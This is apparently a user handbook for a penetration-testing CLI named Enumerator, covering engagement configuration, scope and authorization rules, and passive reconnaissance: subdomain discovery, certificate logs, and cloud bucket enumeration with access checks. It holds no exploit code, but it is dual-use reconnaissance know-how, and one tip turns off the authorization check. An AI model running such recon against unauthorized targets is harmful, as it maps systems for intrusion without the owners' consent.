---
title: "Enumerator Pentester's Handbook"
subtitle: "A Phase-Based Guide to Security Assessment Automation"
author: "Enumerator Team"
date: "$(Get-Date -Format 'MMMM yyyy')"
geometry: margin=1in
fontsize: 11pt
linestretch: 1.15
toc: true
toc-depth: 3
numbersections: true
header-includes:
  - \usepackage{fancyhdr}
  - \pagestyle{fancy}
  - \fancyhead[LE,RO]{\thepage}
  - \fancyhead[RE]{\leftmark}
  - \fancyhead[LO]{\rightmark}
  - \fancyfoot[C]{}
  - \renewcommand{\headrulewidth}{0.4pt}
  - \renewcommand{\footrulewidth}{0pt}
---

# Preface

The **Enumerator Pentester's Handbook** is the definitive guide to conducting comprehensive security assessments using the Enumerator platform. This book follows the natural workflow of a penetration testâ€”from initial configuration through automated regression testingâ€”with real CLI commands embedded throughout.

## Who This Book Is For

- **Penetration testers** seeking to automate and scale their assessments
- **Red teamers** building attack paths across hybrid environments
- **Security consultants** delivering consistent, evidence-based findings
- **DevSecOps engineers** integrating security into CI/CD pipelines
- **Blue teamers** understanding adversary tooling and detection opportunities

## How to Use This Book

Each chapter corresponds to a phase in the assessment lifecycle. Commands are **real and tested**â€”run them against your authorized targets. The book assumes:

1. Enumerator installed (`pip install enumerator` or binary)
2. Database initialized (`enumerator init`)
3. At least one program configured (`enumerator program create`)
4. Auth profiles for authenticated testing (`enumerator auth create`)

## Conventions

| Style | Meaning |
|-------|---------|
| `code` | CLI commands, flags, JSON keys |
| **bold** | UI elements, critical findings |
| `> **âš¡ Pro Tip**` | Workflow optimization |
| `> **âš ï¸ Gotcha**` | Common pitfall |
| `> **ðŸ”— Handoff**` | Chapter dependency |

---

# Chapter 1: Configuration & Environment Setup

## Phase Overview

- **When**: Day 0 - Before any reconnaissance begins
- **Prerequisites**: Enumerator installed, Docker available (for distributed ops)
- **Time**: 30-60 minutes for new engagement; 5 minutes for existing config
- **Deliverables**: 
  - `scanner/configs/<client>.yaml` - Engagement configuration
  - Database initialized with program record
  - Auth profiles for authenticated scanning
  - API keys configured (optional but recommended)
  - Scope rules enforced

---

## 1.1 Quick Start (Minimal Config)

If you just want to scan **right now** with defaults:

```bash
# One-liner: create program, run full assessment
enumerator assess --target examplecorp.com --authorize --config scanner/config.yaml
```

This uses `scanner/config.yaml` defaults and creates `scanner.db` automatically.

**But for real engagements**, you need proper configuration. Read on.

---

## 1.2 Configuration File Anatomy

The config file (`scanner/configs/<client>.yaml`) controls **everything**:

```yaml
# ============================================================
# scanner/configs/examplecorp.yaml - Full example
# ============================================================

settings:
  # --- Concurrency & Performance ---
  concurrency: 50                    # Global concurrent operations
  rate_limit_global: 20.0            # Requests/second globally
  rate_limit_per_host: 5.0           # Requests/second per host
  speed: normal                      # fast | normal | deep
  timeout: 30                        # HTTP timeout seconds
  max_retries: 3                     # Retry failed requests
  
  # --- Output & Storage ---
  report_dir: "reports"              # Base report directory
  per_scan_dirs: true                # Timestamped subdirs per scan
  enable_wal: true                   # SQLite WAL mode (better concurrency)
  
  # --- Authorization (MANDATORY for real engagements) ---
  require_authorization: true        # Block scans without auth
  require_api_key: true              # Require API key for API access
  enable_validation: true            # Validate scope before actions
  egress_guard: true                 # Prevent out-of-scope requests
  
  # --- Audit & Compliance ---
  audit_log: "reports/audit.jsonl"   # Immutable audit trail
  audit_max_size_mb: 100             # Rotate at size
  
  # --- Fingerprinting ---
  fingerprint_db: "data/fingerprints.json"
  custom_fingerprints: []            # Additional fingerprint files
  
  # --- Monitoring ---
  metrics_port: 9090                 # Prometheus metrics (0=disable)
  health_check_interval: 30          # Seconds

# ============================================================
# SCOPE - What you're allowed to test
# ============================================================
scope:
  allow:
    - "examplecorp.com"              # Root domain
    - "*.examplecorp.com"            # All subdomains
    - "203.0.113.0/24"               # IP range (CIDR)
    - "api.examplecorp.com"          # Explicit allow
  
  exclude:
    - "cdn.examplecorp.com"          # CDN - out of scope
    - "static.examplecorp.com"       # Static assets
    - "192.168.0.0/16"               # Internal RFC1918
    - "*.internal.examplecorp.com"   # Internal subdomains
  
  # Advanced scope controls
  max_depth: 5                       # Crawl/link depth limit
  follow_redirects: true             # Follow cross-scope redirects?
  allow_subdomain_enumeration: true  # Allow brute-forcing?

# ============================================================
# AUTHORIZATION - Signed attestation
# ============================================================
authorization:
  program: "examplecorp-2024"        # Program identifier
  roots:
    - "examplecorp.com"
  actions: ["scan", "crawl", "exploit"]  # Allowed actions
  expires: "2024-12-31T23:59:59Z"    # Engagement end
  max_depth: 5
  # Signed by client - stored separately
  # attestation: "base64-signature-here"

# ============================================================
# FINGERPRINTS - Technology detection signatures
# ============================================================
fingerprints:
  - "data/fingerprints.json"         # Built-in (1000+ signatures)
  - "custom/fingerprints.yaml"       # Your custom signatures

# ============================================================
# API KEYS - For passive intelligence (optional)
# ============================================================
# Set via CLI: enumerator apikey set --service X --key Y
# Or embed here (not recommended for shared configs):
# securitytrails_key: "ST_KEY"
# censys_id: "CENSYS_ID"
# censys_secret: "CENSYS_SECRET"
# shodan_key: "SHODAN_KEY"
# virustotal_key: "VT_KEY"
# github_token: "GH_PAT"
```

---

## 1.3 Creating Engagement Config

### Option A: Interactive Wizard (Recommended)

```bash
# Creates config with prompts
enumerator engagement init --root examplecorp.com \
  --program examplecorp-2024 \
  --out scanner/configs/examplecorp.yaml
```

**Prompts you'll see:**
```
Target root domain: examplecorp.com
Program name: examplecorp-2024
Speed profile [fast/normal/deep]: normal
Passive discovery only? [y/N]: n
Report output directory [reports]: reports
Config file to write [scanner/configs/examplecorp.yaml]: 
```

### Option B: Copy & Customize Template

```bash
# Copy default config
cp scanner/config.yaml scanner/configs/examplecorp.yaml

# Edit with your editor
vim scanner/configs/examplecorp.yaml
```

### Option C: Programmatic (CI/CD)

```bash
# Generate from template with env vars
cat > scanner/configs/examplecorp.yaml <<EOF
settings:
  concurrency: ${CONCURRENCY:-50}
  rate_limit_global: ${RATE_GLOBAL:-20.0}
  rate_limit_per_host: ${RATE_PER_HOST:-5.0}
  report_dir: "reports"
  require_authorization: true
  require_api_key: true
  enable_validation: true
  egress_guard: true
  audit_log: "reports/audit.jsonl"

scope:
  allow: ["${TARGET_ROOT}"]
  exclude: []
  max_depth: 5

authorization:
  program: "${PROGRAM_NAME}"
  roots: ["${TARGET_ROOT}"]
  actions: ["scan", "crawl"]
  expires: "${ENGAGEMENT_END}"

fingerprints: []
EOF
```

---

## 1.4 Database Setup

### Default (SQLite - Single User)

```bash
# Nothing to do - creates scanner.db automatically
enumerator program create --name "ExampleCorp 2024" --owner "lead"
```

Output:
```
[green]Created program 1[/green]
```

### Production (PostgreSQL - Team/Shared)

```yaml
# In config.yaml - use PostgreSQL connection string
settings:
  database:
    url: "postgresql://user:pass@db.examplecorp.com:5432/enumerator"
    pool_size: 20
    max_overflow: 10
```

```bash
# Initialize schema
enumerator db migrate --db "postgresql://user:pass@db.examplecorp.com/enumerator"
```

### Database Commands

```bash
# List all programs
enumerator program list --db scanner.db

# Show program details
enumerator program show --program 1 --db scanner.db

# Backup database
enumerator db backup --db scanner.db --out backups/enumerator_$(date +%Y%m%d).db

# Check integrity
enumerator health --db scanner.db
```

---

## 1.5 Program & Team Management

### Create Program

```bash
enumerator program create \
  --name "ExampleCorp 2024 Q1 Assessment" \
  --description "Full scope web + infra assessment" \
  --owner "john.doe@securityfirm.com" \
  --db scanner.db
```

### Create Team & Add Members

```bash
# Create team
enumerator team create --name "Red Team Alpha" --program 1 --db scanner.db

# Add members with roles
enumerator team add-member --team 1 --email "lead@firm.com" --role lead --db scanner.db
enumerator team add-member --team 1 --email "analyst1@firm.com" --role analyst --db scanner.db
enumerator team add-member --team 1 --email "analyst2@firm.com" --role analyst --db scanner.db
enumerator team add-member --team 1 --email "client-pm@client.com" --role viewer --db scanner.db

# List team
enumerator team list-members --team 1 --db scanner.db
```

**Roles:**
| Role | Permissions |
|------|-------------|
| `lead` | Full access, approve findings, sign reports |
| `analyst` | Create/edit findings, run scans, add evidence |
| `viewer` | Read-only, client access |

---

## 1.6 Authorization & Scope Enforcement

### Why It Matters

Every scan command checks authorization. Without it:
```
[bold red]AUTHORIZATION/SCOPE ERROR:[/bold red] 
Target examplecorp.com not authorized for program 1
```

### Create Authorization Profile

```bash
# For authenticated scanning (logged-in areas)
enumerator auth-profile create \
  --name "ExampleCorp App Auth" \
  --program 1 \
  --type form \
  --login-url "https://app.examplecorp.com/login" \
  --username-field "email" \
  --password-field "password" \
  --username "pentest@securityfirm.com" \
  --password "SuperSecretPassword123!" \
  --csrf-token-name "csrf_token" \
  --csrf-token-url "https://app.examplecorp.com/login" \
  --db scanner.db
```

### Validate Auth Profile

```bash
enumerator auth-profile validate --program 1 --id 1 --db scanner.db
```

Output:
```
[green]Auth profile valid - login successful[/green]
Session cookies captured: 3
CSRF token: working
```

### List & Manage Profiles

```bash
# List all profiles for program
enumerator auth-profile list --program 1 --db scanner.db

# Update profile (rotate credentials)
enumerator auth-profile update --program 1 --id 1 \
  --password "NewPassword456!" --db scanner.db

# Delete profile
enumerator auth-profile delete --program 1 --id 1 --db scanner.db
```

---

## 1.7 Scope Rules Management

### Add Allow Rules

```bash
# Root domain
enumerator program scope add --program 1 \
  --type domain --value "examplecorp.com" --allow --db scanner.db

# Wildcard subdomains
enumerator program scope add --program 1 \
  --type domain --value "*.examplecorp.com" --allow --db scanner.db

# IP range
enumerator program scope add --program 1 \
  --type cidr --value "203.0.113.0/24" --allow --db scanner.db

# Specific subdomain
enumerator program scope add --program 1 \
  --type domain --value "api.examplecorp.com" --allow --db scanner.db
```

### Add Deny Rules (Exclusions)

```bash
# CDN
enumerator program scope add --program 1 \
  --type domain --value "cdn.examplecorp.com" --deny --db scanner.db

# Internal
enumerator program scope add --program 1 \
  --type domain --value "*.internal.examplecorp.com" --deny --db scanner.db

# RFC1918
enumerator program scope add --program 1 \
  --type cidr --value "10.0.0.0/8" --deny --db scanner.db
enumerator program scope add --program 1 \
  --type cidr --value "172.16.0.0/12" --deny --db scanner.db
enumerator program scope add --program 1 \
  --type cidr --value "192.168.0.0/16" --deny --db scanner.db
```

### List & Test Scope

```bash
# List all rules
enumerator program scope list --program 1 --db scanner.db

# Test if target in scope
enumerator program scope check --program 1 \
  --target "dev.examplecorp.com" --db scanner.db
```

Output:
```
[green]ALLOWED[/green] - Matches: *.examplecorp.com (allow)
```

---

## 1.8 API Keys for Passive Intelligence

### Set via CLI (Recommended - Not in Config File)

```bash
enumerator apikey set --service securitytrails --key "ST_API_KEY_HERE"
enumerator apikey set --service censys --key "CENSYS_API_ID" --secret "CENSYS_API_SECRET"
enumerator apikey set --service shodan --key "SHODAN_API_KEY"
enumerator apikey set --service virustotal --key "VT_API_KEY"
enumerator apikey set --service github --key "GH_PAT_TOKEN"
```

### List Configured Keys

```bash
enumerator apikey list
```

Output:
```
securitytrails: ****_KEY (set)
censys: ID=****_ID, Secret=**** (set)
shodan: ****_KEY (set)
virustotal: ****_KEY (set)
github: ****_TOKEN (set)
```

### Where to Get Keys (Free Tiers)

| Service | URL | Free Tier |
|---------|-----|-----------|
| SecurityTrails | securitytrails.com/app/api | 50 queries/mo |
| Censys | censys.io/register | 250 queries/mo |
| Shodan | account.shodan.io/register | 100 queries/mo |
| VirusTotal | virustotal.com/gui/sign-up | 4 req/min |
| GitHub | github.com/settings/tokens | Unlimited |

> **âš¡ Pro Tip**: Keys stored in `~/.config/enumerator/apikeys.yaml` - survives config changes.

---

## 1.9 Environment Variables (Set Once)

Add to your shell profile (`.bashrc`, `.zshrc`, PowerShell `$PROFILE`):

```bash
# ~/.bashrc or ~/.zshrc
export SCANNER_CONFIG="scanner/configs/examplecorp.yaml"
export SCANNER_DB="scanner.db"
export SCANNER_AUDIT_LOG="reports/audit.jsonl"

# For distributed workers
export SCANNER_HOST="0.0.0.0"
export SCANNER_PORT="8088"
export SCANNER_API_RATE_LIMIT="120"
```

**Then all commands work without flags:**
```bash
enumerator intelligence passive-dns --program 1 --root examplecorp.com
enumerator vuln scan --target examplecorp.com --program 1
enumerator workflow full --target examplecorp.com --authorize
```

---

## 1.10 Fingerprint Database

### Built-in (1000+ signatures)

```bash
# List all fingerprints
enumerator fingerprints list --config scanner/configs/examplecorp.yaml
```

### Add Custom Fingerprints

```yaml
# custom/fingerprints.yaml
- service: "CustomApp"
  cname_pattern: "customapp\\.examplecorp\\.com"
  confidence: 90
  headers:
    X-CustomApp-Version: ".*"
  body_patterns:
    - "CustomApp v([0-9.]+)"
```

```bash
enumerator fingerprints list --config scanner/configs/examplecorp.yaml
# Shows your custom signatures merged with built-in
```

---

## 1.11 Multi-Tenant Setup (MSSP/Multi-Client)

### Create Tenant

```bash
enumerator tenant create \
  --name "ExampleCorp" \
  --slug "examplecorp" \
  --db scanner.db
```

### Switch Tenant Context

```bash
# All subsequent commands use this tenant
enumerator tenant switch --tenant examplecorp --db scanner.db
```

### List Tenants

```bash
enumerator tenant list --db scanner.db
```

---

## 1.12 Quick Reference Card

| Task | Command |
|------|---------|
| Create engagement config | `enumerator engagement init --root X --program Y --out Z` |
| Create program | `enumerator program create --name "X" --owner "Y"` |
| List programs | `enumerator program list` |
| Create team | `enumerator team create --name "X" --program N` |
| Add team member | `enumerator team add-member --team N --email "X" --role Y` |
| Create auth profile | `enumerator auth-profile create --name "X" --program N --type form --login-url "Y" ...` |
| Validate auth profile | `enumerator auth-profile validate --program N --id M` |
| Add scope allow | `enumerator program scope add --program N --type domain --value "X" --allow` |
| Add scope deny | `enumerator program scope add --program N --type domain --value "X" --deny` |
| List scope | `enumerator program scope list --program N` |
| Set API key | `enumerator apikey set --service X --key Y` |
| List API keys | `enumerator apikey list` |
| Set env vars | `export SCANNER_CONFIG=... SCANNER_DB=...` |
| Health check | `enumerator health` |
| Backup DB | `enumerator db backup --out backup.db` |

---

## 1.13 Pro Tips & Gotchas

> **âš¡ Pro Tip**: Use per-engagement configs (`scanner/configs/client.yaml`) not the global config. Keeps scopes, auth, and API keys isolated.

> **âš¡ Pro Tip**: Set `SCANNER_CONFIG` and `SCANNER_DB` in your shell profile. Saves 10+ flags per command.

> **âš ï¸ Gotcha**: `require_authorization: true` (default) blocks ALL scans without `--authorize` flag or valid attestation. For testing, set `false` in config.

> **âš ï¸ Gotcha**: Scope rules are **evaluated in order** - first match wins. Put specific allows before wildcard allows.

> **âš ï¸ Gotcha**: Auth profiles store credentials **in database**. Rotate after engagement: `auth-profile update --password "new"`

> **âš ï¸ Gotcha**: API keys in config file = committed to git. Use `apikey set` CLI instead (stores in `~/.config/enumerator/`).

> **ðŸ”— Handoff**: Chapter 2 uses the program ID, scope rules, and API keys configured here. The `examplecorp.yaml` and program `1` are referenced throughout.

---

## 1.14 Integration with Next Phase

**Chapter 2 (Passive Recon) consumes:**
- Program ID (`1`) for data storage
- Scope allow rules (root domain `examplecorp.com`)
- API keys (SecurityTrails, Censys, etc. for passive DNS/SSL)
- Config file path (`scanner/configs/examplecorp.yaml`)

**Artifacts produced in Chapter 2:**
- Subdomains â†’ stored as assets in database
- SSL certificates â†’ certificate transparency data
- Cloud assets â†’ S3/GCS/Azure buckets
- Infrastructure map â†’ IPs, CDNs, cloud providers

**All fed automatically into database** - Chapter 3 queries them directly.


---

# Chapter 2: Passive Reconnaissance

## Phase Overview

- **When**: Day 1 of engagement - before any target interaction
- **Prerequisites**: Chapter 1 complete (config, program, API keys, scope)
- **Time**: 15-45 minutes (mostly API wait time)
- **Deliverables**: 
  - 100-500+ subdomains discovered
  - Historical SSL certificates (1000+)
  - Cloud storage buckets (S3/GCS/Azure)
  - DNS records & WHOIS data
  - Infrastructure map (IPs, CDNs, cloud providers)
  - All stored in database for Chapter 3+

> **ðŸ”— Handoff**: Uses program ID `1`, config `scanner/configs/examplecorp.yaml`, API keys from Chapter 1. All output auto-stored in database.

---

## 2.1 Quick Reference Table

| Intelligence Type | Command | Key Flags | Requires API Key |
|-------------------|---------|-----------|------------------|
| Passive DNS | `intelligence passive-dns` | `--source`, `--root` | Yes (except crt.sh) |
| SSL/CT History | `intelligence ssl-history` | `--root`, `--max-certs` | No (public CT logs) |
| Cloud Assets | `intelligence cloud-assets` | `--provider`, `--check-perms` | Yes (AWS/GCP/Azure creds) |
| DNS Records | `intelligence dns` | `--target`, `--out` | No |
| WHOIS/RDAP | `intelligence whois` | `--target`, `--out` | No |
| List Targets | `intelligence targets` | `--type` | No |
| App Inventory | `intelligence applications` | - | No |
| Cert Analysis | `intelligence cert` | `--asset`, `--discover` | No |
| Infra Map | `intelligence infra` | - | No |
| Crawl (passive) | `intelligence crawl` | `--seed`, `--max-pages` | No |
| API Discovery | `intelligence apis` | `--openapi` | No |

---

## 2.2 Passive DNS Enumeration

### Command

```bash
enumerator intelligence passive-dns --program 1 \
  --root examplecorp.com \
  --source securitytrails --source censys --source crt_sh --source virustotal \
  --config scanner/configs/examplecorp.yaml --db scanner.db
```

### Flags

| Flag | Description | Default |
|------|-------------|---------|
| `--program` | Program ID (from Chapter 1) | Required |
| `--root` | Root domain (e.g., examplecorp.com) | Required |
| `--source` | Repeatable: securitytrails, censys, farsight, virustotal, passivetotal, crt_sh, threatcrowd, dnsdumpster | All enabled |
| `--config` | Config file path | `scanner/config.yaml` |
| `--db` | Database path | `scanner.db` |

### Sources Comparison

| Source | Type | Subdomains | Historical | Rate Limit |
|--------|------|------------|------------|------------|
| SecurityTrails | Commercial | High | Yes | 50/mo free |
| Censys | Internet scan | High | Yes | 250/mo free |
| crt.sh | CT logs | Medium | Yes | None |
| VirusTotal | Community | Medium | Yes | 4/min free |
| Farsight | Commercial | Very High | Yes | Paid only |
| PassiveTotal | Commercial | High | Yes | Paid only |
| ThreatCrowd | Community | Low | No | None |
| DNSDumpster | Community | Low | No | None |

### Expected Output

```
[green]Passive DNS collected for examplecorp.com[/green]
  Total subdomains: 247
  Sources queried: 4
    securitytrails      89 subdomains  (id: src_01)
    censys              156 subdomains  (id: src_02)
    crt_sh              203 subdomains  (id: src_03)
    virustotal          67 subdomains  (id: src_04)

Subdomains found:
  api.examplecorp.com
  admin.examplecorp.com
  dev.examplecorp.com
  staging.examplecorp.com
  mail.examplecorp.com
  vpn.examplecorp.com
  gitlab.examplecorp.com
  jenkins.examplecorp.com
  ...
```

### What Gets Stored

Each subdomain becomes an **asset** in database:
- Type: `domain`
- Value: `api.examplecorp.com`
- Source: `securitytrails`
- Criticality: Scored automatically (0-10)
- Timestamp: Collection time

---

## 2.3 SSL Certificate History (Certificate Transparency)

### Command

```bash
enumerator intelligence ssl-history --program 1 \
  --root examplecorp.com \
  --max-certs 5000 \
  --config scanner/configs/examplecorp.yaml --db scanner.db
```

### Flags

| Flag | Description | Default |
|------|-------------|---------|
| `--max-certs` | Max certificates per CT log | 10000 |
| `--source` | Specific CT log URLs (repeatable) | All known logs |

### Expected Output

```
[green]SSL History collected for examplecorp.com[/green]
  Total certificates: 1,234
  Total subdomains: 89
  Logs queried: 12
    Google 'Argon2024'                    certs:   145 subs:    23
    Cloudflare 'Nimbus2024'               certs:   234 subs:    31
    DigiCert 'Yeti2024'                   certs:   187 subs:    18
    Let's Encrypt 'Oak2024'               certs:   456 subs:    42
    Sectigo 'Saber2024'                   certs:   112 subs:    12
    ...

[cyan]New subdomains from CT logs:[/cyan]
  payments.examplecorp.com
  sso.examplecorp.com
  webmail.examplecorp.com
  ...
```

### Why CT Logs Matter

- **Historical view**: Certificates from years ago
- **Internal hosts**: Often reveal `dev-`, `staging-`, `internal-` subdomains
- **Expiry tracking**: Find soon-to-expire or expired certs
- **Wildcard discovery**: `*.examplecorp.com` certs reveal scope

---

## 2.4 Cloud Asset Enumeration

### Command

```bash
enumerator intelligence cloud-assets --program 1 \
  --root examplecorp.com \
  --provider aws --provider gcp --provider azure \
  --max-buckets 5000 --check-perms \
  --config scanner/configs/examplecorp.yaml --db scanner.db
```

### Flags

| Flag | Description | Default |
|------|-------------|---------|
| `--provider` | Repeatable: aws, gcp, azure | All enabled |
| `--max-buckets` | Max buckets to check per provider | 5000 |
| `--check-perms/--no-check-perms` | Test public access | Enabled |

### Prerequisites (API Credentials)

```yaml
# In config.yaml or via apikey set:
aws_access_key: "AKIA..."
aws_secret_key: "SECRET..."
aws_region: "us-east-1"

gcp_project: "examplecorp-prod"
gcp_credentials: "/path/to/service-account.json"

azure_subscription_id: "SUB_ID"
azure_tenant_id: "TENANT_ID"
azure_client_id: "CLIENT_ID"
azure_client_secret: "SECRET"
```

### Expected Output

```
[green]Cloud assets enumerated for examplecorp.com[/green]
  Total assets: 23
  Public assets: 3
  aws: 12 assets (2 public)
    s3: 8
    ebs: 4
  gcp: 7 assets (1 public)
    gcs: 7
  azure: 4 assets (0 public)
    blob: 4

Discovered assets:
  aws/s3: examplecorp-backups [green]PUBLIC[/green]
  aws/s3: examplecorp-logs [green]PUBLIC[/green]
  gcs/gcs: examplecorp-exports [green]PUBLIC[/green]
  aws/s3: examplecorp-internal (private)
  ...
```

### Permission Check Details

For each bucket, tests:
- `ListObjects` - Can list files?
- `GetObject` - Can download files?
- `PutObject` - Can upload? (dangerous)
- `DeleteObject` - Can delete? (critical)

---

## 2.5 DNS Records & WHOIS

### DNS Intelligence

```bash
# Multi-resolver DNS collection with caching
enumerator intelligence dns --program 1 \
  --target examplecorp.com \
  --out dns_intel.json \
  --db scanner.db
```

Output (JSON):
```json
{
  "target": "examplecorp.com",
  "records": {
    "A": ["203.0.113.10", "203.0.113.11"],
    "AAAA": ["2600:1f18:1234::10"],
    "MX": ["10 mail.examplecorp.com"],
    "NS": ["ns1.examplecorp.com", "ns2.examplecorp.com"],
    "TXT": ["v=spf1 include:_spf.google.com ~all"],
    "CNAME": ["cdn.examplecorp.com -> d123.cloudfront.net"]
  },
  "resolvers_used": ["1.1.1.1", "8.8.8.8", "9.9.9.9"],
  "timestamp": "2024-01-15T10:30:00Z"
}
```

### WHOIS/RDAP Registration Data

```bash
enumerator intelligence whois --program 1 \
  --target examplecorp.com \
  --out whois_intel.json \
  --db scanner.db
```

Output:
```json
{
  "domain": "examplecorp.com",
  "registrar": "MarkMonitor Inc.",
  "created": "2000-01-01T00:00:00Z",
  "expires": "2030-01-01T00:00:00Z",
  "name_servers": ["ns1.examplecorp.com", "ns2.examplecorp.com"],
  "status": ["clientTransferProhibited", "clientUpdateProhibited"],
  "registrant_org": "ExampleCorp Inc.",
  "registrant_email": "domains@examplecorp.com"
}
```

---

## 2.6 Normalized Targets & Criticality

### List All Discovered Targets

```bash
enumerator intelligence targets --program 1 --db scanner.db
```

Output:
```
  9 domain      examplecorp.com
  8 domain      api.examplecorp.com
  7 domain      admin.examplecorp.com
  6 domain      dev.examplecorp.com
  5 domain      staging.examplecorp.com
  4 domain      mail.examplecorp.com
  3 domain      vpn.examplecorp.com
  3 domain      payments.examplecorp.com
  2 domain      cdn.examplecorp.com
  ...
```

**Criticality scoring (0-10):**
- 9-10: Production root, auth systems, payments
- 7-8: Admin panels, APIs, internal tools
- 5-6: Staging, dev, test environments
- 3-4: Marketing, blog, static sites
- 1-2: CDN, redirects, parked domains

### Filter by Type

```bash
# Only domains
enumerator intelligence targets --program 1 --type domain --db scanner.db

# Only IPs
enumerator intelligence targets --program 1 --type ip --db scanner.db

# Only CIDRs
enumerator intelligence targets --program 1 --type cidr --db scanner.db
```

---

## 2.7 Application Inventory

### List Discovered Technologies

```bash
enumerator intelligence applications --program 1 --db scanner.db
```

Output:
```
WordPress          6.4.2          cms            examplecorp.com
nginx              1.24.0         web_server     examplecorp.com
React              18.2.0         frontend       app.examplecorp.com
Node.js            20.10.0        backend        api.examplecorp.com
PostgreSQL         15.4           database       db.examplecorp.com
Redis              7.2.0          cache          cache.examplecorp.com
Kubernetes         1.28.0         orchestration  k8s.examplecorp.com
Elasticsearch      8.11.0         search         search.examplecorp.com
```

**Sources**: Passive DNS, SSL certs, HTTP headers, HTML fingerprints, JS analysis

---

## 2.8 Certificate Analysis

### Check Certificate Status

```bash
enumerator intelligence cert --program 1 \
  --asset examplecorp.com \
  --db scanner.db
```

Output:
```
[green]Certificate status for examplecorp.com[/green]
  Subject: CN=examplecorp.com
  Issuer: Let's Encrypt (R3)
  Valid: 2024-01-15 to 2024-04-14
  Days remaining: 89
  SANs: examplecorp.com, www.examplecorp.com, api.examplecorp.com
  Key: RSA 2048
  Signature: SHA256
  CT logs: 3 entries
```

### Discover Subdomains from SANs

```bash
enumerator intelligence cert --program 1 \
  --asset examplecorp.com \
  --discover \
  --db scanner.db
```

Output:
```
examplecorp.com
www.examplecorp.com
api.examplecorp.com
admin.examplecorp.com
mail.examplecorp.com
vpn.examplecorp.com
```

> **âš¡ Pro Tip**: Run `--discover` on every certificate found. Wildcard certs (`*.examplecorp.com`) reveal full subdomain scope.

---

## 2.9 Infrastructure Mapping

### List IP Infrastructure

```bash
enumerator intelligence infra --program 1 --db scanner.db
```

Output:
```
203.0.113.10     cloud=aws       cdn=cloudflare   org=ExampleCorp Inc
203.0.113.11     cloud=aws       cdn=cloudflare   org=ExampleCorp Inc
198.51.100.5     cloud=gcp       cdn=-            org=Google Cloud
203.0.113.50     cloud=-         cdn=akamai       org=Akamai Technologies
203.0.113.100    cloud=azure     cdn=-            org=Microsoft Azure
```

**Columns:**
- IP address
- Cloud provider (AWS/GCP/Azure/DigitalOcean/etc.)
- CDN provider (Cloudflare/Akamai/Fastly/CloudFront)
- Organization (from WHOIS/ASN)

---

## 2.10 Passive Web Crawling (Zero-Interaction)

### Crawl Without JavaScript

```bash
enumerator intelligence crawl --program 1 \
  --seed https://examplecorp.com \
  --max-pages 500 \
  --db scanner.db
```

Output:
```
[green]Crawl complete: pages=234 endpoints=1,847 js=89[/green]
```

**What it collects:**
- URLs discovered (stored as `url` assets)
- JavaScript files (stored as `js_file` assets)
- API endpoints from HTML/JS (stored as `api_endpoint` assets)
- Forms, inputs, parameters
- Links, redirects
- **No JavaScript execution** - purely static HTML parsing

### Discover APIs from Crawl

```bash
enumerator intelligence apis --program 1 \
  --db scanner.db
```

Output:
```
[green]API discovery: {"endpoints": 47, "openapi_paths": 0, "graphql": 1}[/green]
```

### Import OpenAPI/Swagger Spec

```bash
enumerator intelligence apis --program 1 \
  --openapi api-spec.json \
  --db scanner.db
```

---

## 2.11 Graph Neighbors (Asset Relationships)

### Show First-Degree Connections

```bash
enumerator intelligence neighbors --program 1 \
  --asset api.examplecorp.com \
  --db scanner.db
```

Output:
```
[cyan]nodes=12 edges=18[/cyan]
```

**Relationship types stored:**
- `resolves_to` (domain â†’ IP)
- `hosts` (IP â†’ domain)
- `certificate_for` (cert â†’ domain)
- `subdomain_of` (sub â†’ root)
- `cname_to` (alias â†’ target)
- `hosted_on` (domain â†’ cloud provider)
- `uses_technology` (asset â†’ tech)

---

## 2.12 Asset Lifecycle Changes (Diff)

### Compare Current vs Previous

```bash
enumerator intelligence diff --program 1 --db scanner.db
```

Output:
```
[green]targets=247 changes=12[/green]
  NEW: payments.examplecorp.com (source: crt_sh)
  NEW: sso.examplecorp.com (source: ssl-history)
  REMOVED: old-api.examplecorp.com (was: securitytrails)
  CHANGED: dev.examplecorp.com IP: 203.0.113.10 -> 203.0.113.11
```

> **ðŸ”— Handoff**: Run this at start of each engagement day to see what changed overnight.

---

## 2.13 Export Intelligence Bundle

### JSON Export (Full Graph)

```bash
enumerator intelligence export --program 1 \
  --out intel_bundle.json \
  --format json \
  --db scanner.db
```

### GraphML Export (Visualization)

```bash
enumerator intelligence export --program 1 \
  --out intel_bundle.graphml \
  --format graphml \
  --db scanner.db
```

**Import into:** Gephi, Cytoscape, Neo4j Bloom, yEd

---

## 2.14 Complete Passive Recon Workflow

### One-Shot Full Passive Recon

```bash
#!/bin/bash
# passive_recon.sh - Run all passive collection

PROGRAM=1
ROOT=examplecorp.com
CONFIG=scanner/configs/examplecorp.yaml
DB=scanner.db

echo "[+] Passive DNS..."
enumerator intelligence passive-dns --program $PROGRAM --root $ROOT \
  --source securitytrails --source censys --source crt_sh --source virustotal \
  --config $CONFIG --db $DB

echo "[+] SSL/CT History..."
enumerator intelligence ssl-history --program $PROGRAM --root $ROOT \
  --max-certs 5000 --config $CONFIG --db $DB

echo "[+] Cloud Assets..."
enumerator intelligence cloud-assets --program $PROGRAM --root $ROOT \
  --provider aws --provider gcp --provider azure \
  --max-buckets 5000 --check-perms --config $CONFIG --db $DB

echo "[+] DNS Records..."
enumerator intelligence dns --program $PROGRAM --target $ROOT --out dns.json --db $DB

echo "[+] WHOIS..."
enumerator intelligence whois --program $PROGRAM --target $ROOT --out whois.json --db $DB

echo "[+] Passive Crawl..."
enumerator intelligence crawl --program $PROGRAM --seed https://$ROOT --max-pages 500 --db $DB

echo "[+] API Discovery..."
enumerator intelligence apis --program $PROGRAM --db $DB

echo "[+] Summary..."
enumerator intelligence targets --program $PROGRAM --db $DB
enumerator intelligence applications --program $PROGRAM --db $DB
enumerator intelligence infra --program $PROGRAM --db $DB

echo "[+] Export..."
enumerator intelligence export --program $PROGRAM --out intel_bundle.json --format json --db $DB
```

---

## 2.15 Pro Tips & Gotchas

> **âš¡ Pro Tip**: Run passive recon **daily** during engagement. New subdomains appear in CT logs within hours of cert issuance.

> **âš¡ Pro Tip**: Use `--source crt_sh` **without API keys** - it's free and often finds 30-50% of subdomains.

> **âš¡ Pro Tip**: Cloud asset enumeration **requires credentials**. Without them, only public bucket discovery works (limited).

> **âš ï¸ Gotcha**: Passive DNS sources have **rate limits**. Space runs across days or use paid tiers.

> **âš ï¸ Gotcha**: `intelligence crawl` is **passive only** - no JS execution. For SPA sites, use Chapter 8 browser automation.

> **âš ï¸ Gotcha**: WHOIS data varies by TLD. Some registrars redact everything (GDPR).

> **âš ï¸ Gotcha**: Criticality scores are **heuristics**. Manually review high-value targets (admin, payments, auth).

